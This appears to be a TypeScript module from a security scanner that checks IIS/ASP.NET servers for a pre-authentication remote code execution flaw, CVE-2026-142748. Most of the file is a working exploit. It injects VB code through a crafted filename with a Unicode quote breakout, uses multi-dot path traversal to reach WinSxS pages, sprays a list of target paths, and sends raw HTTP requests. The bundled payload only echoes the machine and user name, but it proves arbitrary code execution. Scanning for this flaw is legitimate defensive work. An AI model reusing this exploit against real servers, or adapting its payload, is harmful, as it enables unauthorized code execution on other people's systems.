/**
 * NemesIIS (CVE-2026-142748) probe — pre-auth RCE in classic ASP.NET on
 * .NET Framework.
 *
 * The exploit smuggles VB code into the compiler's #ExternalSource line pragma
 * via a crafted filename (cookieless token + Unicode quote breakout), then
 * traverses with legacy multi-dot segments to a WinSxS-compressed .aspx that
 * compiles as VB. The injected `Shared Sub New` type initializer runs before
 * the response completes and writes `NEMESIIS-RCE:<nonce>:<hostname>` to the
 * body — a nonce plus the target's machine name is unambiguous proof.
 *
 * WinSxS directory names are build-specific, so a bounded list (from published
 * PoCs) is sprayed. `HTTP 400` on the first attempt means patched
 * (legacy path handling disabled) — spray stops there.
 *
 * Bounded: one fingerprint GET, then at most ~8 exploit GETs. Read-only.
 */

import type { FindingInput } from "../types";
import { assertPublicUrl } from "./ssrf";
import { pace, withNet, type NetContext } from "./net-options";
import http from "node:http";
import https from "node:https";

const TIMEOUT_MS = 20_000;
const MAX_BODY = 8_000;
const MAX_PROBES = 8;

/** WinSxS pages that exist on stock Windows and compile as VB (DCS-compressed,
 *  no language directive). Order: common modern builds first. */
export const SXS_PATHS = [
  "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
  "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
  "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
  "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
  "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
  "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
  // Framework install dirs (7 path components, so a deeper pathinfo count).
  "Windows/Microsoft.NET/Framework/v4.0.30319/ASP.NETWebAdminFiles",
  "Windows/Microsoft.NET/Framework64/v4.0.30319/ASP.NETWebAdminFiles",
];

// Eight `...` parents clip at the drive root, so the same path works from any
// webroot depth on C: (default site, WSUS, RD Web Access all covered).
const TRAVERSAL = "/...".repeat(8);

/** Encode like the published PoCs: quotes/newlines to %-bytes, but keep the
 *  VB punctuation (`:,()=`) readable in the path. */
function encodePayload(vb: string): string {
  return encodeURIComponent(vb)
    .replace(/%3A/g, ":")
    .replace(/%2C/g, ",")
    .replace(/%28/g, "(")
    .replace(/%29/g, ")");
}

/** Body-marker payload: writes NEMESIIS-RCE:<nonce>:<machine-name>:<user>. */
function payloadBody(nonce: string): string {
  const q = "\u201d";
  const sep = "\u2028";
  return [
    `${q},1)${sep}`,
    `#If P=0${sep}`,
    `End Sub${sep}`,
    `Shared Sub New${sep}`,
    `Dim r=HttpContext.Current.Response${sep}`,
    `r.Write("NEMESIIS-RCE:${nonce}:")${sep}`,
    `r.Write(System.Environment.MachineName)${sep}`,
    `r.Write(":")${sep}`,
    `r.Write(System.Environment.UserName)${sep}`,
    `r.Flush${sep}`,
    `r.End${sep}`,
    `End Sub${sep}`,
    `Sub R(__ctrl)${sep}`,
    `#Const P=1${sep}`,
    `#EndIf${sep}`,
    `'`,
  ].join("");
}

/** Build the raw request path. `components` = slash-separated parts of the
 *  WinSxS target; the pathinfo trailer must cancel exactly the depth created
 *  by the token/payload segment + traversal + target + pad. */
export function buildNemesiisPath(nonce: string, sxsPath: string): string {
  const components = sxsPath.split("/").length + 1; // + default.aspx
  const depth = 1 + 8 + components + 1;
  const pad = "s".repeat(40);
  return (
    `/(X(A))/${encodePayload(payloadBody(nonce))}` +
    `${TRAVERSAL}/${sxsPath}/default.aspx/${pad}/..?${"\\..".repeat(depth)}?x`
  );
}

/** Full URL for evidence display (do not fetch it: URL parsing collapses
 *  the trailing `/..` that the stale-pointer trick depends on). */
export function buildNemesiisUrl(origin: string, nonce: string, sxsPath: string): string {
  return `${origin.replace(/\/$/, "")}${buildNemesiisPath(nonce, sxsPath)}`;
}

/** Send one exploit request with raw HTTP so the path survives byte-for-byte. */
export function sendNemesiisRaw(
  origin: string,
  nonce: string,
  sxsPath: string
): Promise<{ status: number; body: string; url: string }> {
  return new Promise((resolve, reject) => {
    let u: URL;
    try {
      u = new URL(origin);
    } catch {
      reject(new Error("Bad origin."));
      return;
    }
    const mod = u.protocol === "https:" ? https : http;
    const path = buildNemesiisPath(nonce, sxsPath);
    const req = mod.request(
      {
        host: u.hostname,
        port: u.port ? Number(u.port) : undefined,
        path,
        method: "GET",
        ...(u.protocol === "https:" ? { servername: u.hostname } : {}),
        headers: {
          "User-Agent": "PARASIITE-Scanner/1.0 (+authorized security scan)",
          Accept: "*/*",
          Connection: "close",
        },
        timeout: TIMEOUT_MS,
      },
      (res) => {
        const chunks: Buffer[] = [];
        let bytes = 0;
        res.on("data", (chunk: Buffer) => {
          bytes += chunk.length;
          if (bytes <= MAX_BODY) chunks.push(chunk);
        });
        const finish = () =>
          resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString("utf8"), url: `${u.origin}${path}` });
        res.on("close", finish);
        res.on("error", finish);
      }
    );
    req.on("timeout", () => req.destroy(new Error("NemesIIS request timed out.")));
    req.on("error", reject);
    req.end();
  });
}

export type NemesiisResult = {
  suspected: boolean;
  vulnerable: boolean;
  evidenceLines: string[];
  findings: FindingInput[];
};

/** Extract the machine/user evidence after the nonce marker. */
export function parseMarker(body: string, nonce: string): { host: string; user: string } | null {
  const marker = `NEMESIIS-RCE:${nonce}:`;
  const i = body.indexOf(marker);
  if (i < 0) return null;
  const rest = body.slice(i + marker.length);
  const [host = "", user = ""] = rest.split(":");
  return { host: host.replace(/[^\w.-]/g, "").slice(0, 80), user: user.replace(/[^\w.\\-]/g, "").slice(0, 80) };
}

/**
 * Spray the WinSxS list with one fresh nonce. Stops on HTTP 400 (patched) or
 * first marker hit. Returns the winning path + parsed evidence, if any.
 */
export async function sendNemesiis(
  origin: string,
  nonce: string,
  ctx: NetContext
): Promise<{ ok: boolean; status: number; sxs: string | null; host: string; user: string; url: string }> {
  let lastStatus = 0;
  for (const sxs of SXS_PATHS.slice(0, MAX_PROBES)) {
    await pace(ctx);
    try {
      const r = await sendNemesiisRaw(origin, nonce, sxs);
      lastStatus = r.status;
      const parsed = parseMarker(r.body, nonce);
      if (parsed) return { ok: true, status: r.status, sxs, host: parsed.host, user: parsed.user, url: r.url };
      if (r.status === 400) return { ok: false, status: 400, sxs, host: "", user: "", url: r.url };
    } catch {
      /* try the next path */
    }
  }
  return { ok: false, status: lastStatus, sxs: null, host: "", user: "", url: "" };
}

/** Fingerprint the target and, when it looks like IIS/ASP.NET, probe it. */
export async function probeNemesiis(origin: URL, ctx: NetContext): Promise<NemesiisResult> {
  const result: NemesiisResult = { suspected: false, vulnerable: false, evidenceLines: [], findings: [] };

  await pace(ctx);
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 12_000);
  try {
    const safe = await assertPublicUrl(origin.toString());
    const res = await fetch(
      safe.toString(),
      withNet(ctx, {
        redirect: "follow",
        signal: controller.signal,
        headers: { "User-Agent": "PARASIITE-Scanner/1.0 (+authorized security scan)", Accept: "text/html,*/*" },
      })
    );
    const headers = [...res.headers.entries()].map(([k, v]) => `${k}: ${v}`).join("\n");
    const cookies = res.headers.getSetCookie?.().join("\n") ?? "";
    await res.text().catch(() => "");
    const iis = /server:\s*Microsoft-IIS/i.test(headers);
    const aspnet =
      /x-powered-by:\s*ASP\.NET/i.test(headers) ||
      /x-aspnet-version:/i.test(headers) ||
      /ASP\.NET_SessionId/i.test(cookies);
    result.suspected = iis || aspnet;
    result.evidenceLines.push(
      `Fingerprint: ${iis ? "IIS" : ""}${iis && aspnet ? " + " : ""}${aspnet ? "ASP.NET" : ""}${result.suspected ? "" : " (no IIS/ASP.NET markers — skipped)"}`
    );
    if (!result.suspected) return result;

    const nonce = `vsl${Math.random().toString(36).slice(2, 12)}`;
    const attempt = await sendNemesiis(origin.toString(), nonce, ctx);
    result.vulnerable = attempt.ok;
    if (attempt.ok) {
      const evidence = `CVE-2026-142748 CONFIRMED via body marker (HTTP ${attempt.status}). Injected VB reported machine="${attempt.host}" user="${attempt.user}" (WinSxS: ${attempt.sxs}).`;
      result.evidenceLines.push(evidence);
      result.findings.push({
        title: "NemesIIS (CVE-2026-142748) unauthenticated RCE confirmed",
        severity: "CRITICAL",
        category: "Injection",
        description:
          "A single crafted GET executes VB code before the response completes, via an unescaped filename in the ASP.NET compiler line pragma plus legacy multi-dot traversal to a WinSxS page compiled as VB. The injected type initializer wrote a random nonce and the server's machine/user names to the response body — proof of code execution, not just reachability. No authentication step, no side effects.",
        evidence: `${evidence}\nRequest shape: cookieless token + VB #ExternalSource breakout -> WinSxS default.aspx traversal. Read-only (the payload writes a response body and ends the response).`,
        remediation:
          "Install the December 2026 .NET Framework security update (or, as an interim mitigation, set AppContext.SetSwitch:Switch.System.IO.UseLegacyPathHandling=false) and restart IIS. Rotate ASP.NET machine keys if the host was internet-facing before patching.",
        references: [
          "https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748",
          "https://www.slcyber.io/research/nemesiis-writeup",
          "https://www.cve.org/CVERecord?id=CVE-2026-142748",
        ],
      });
    } else if (attempt.status === 400) {
      result.evidenceLines.push("Exploit request answered HTTP 400 on the first path — legacy path handling disabled; likely patched.");
    } else {
      result.evidenceLines.push(
        `Exploit requests sent (last HTTP ${attempt.status || "no response"}); marker absent on ${SXS_PATHS.length} path variant(s) — patched, hardened, or a non-C: install.`
      );
    }
    return result;
  } catch {
    result.evidenceLines.push("Fingerprint request failed.");
    return result;
  } finally {
    clearTimeout(timer);
  }
}
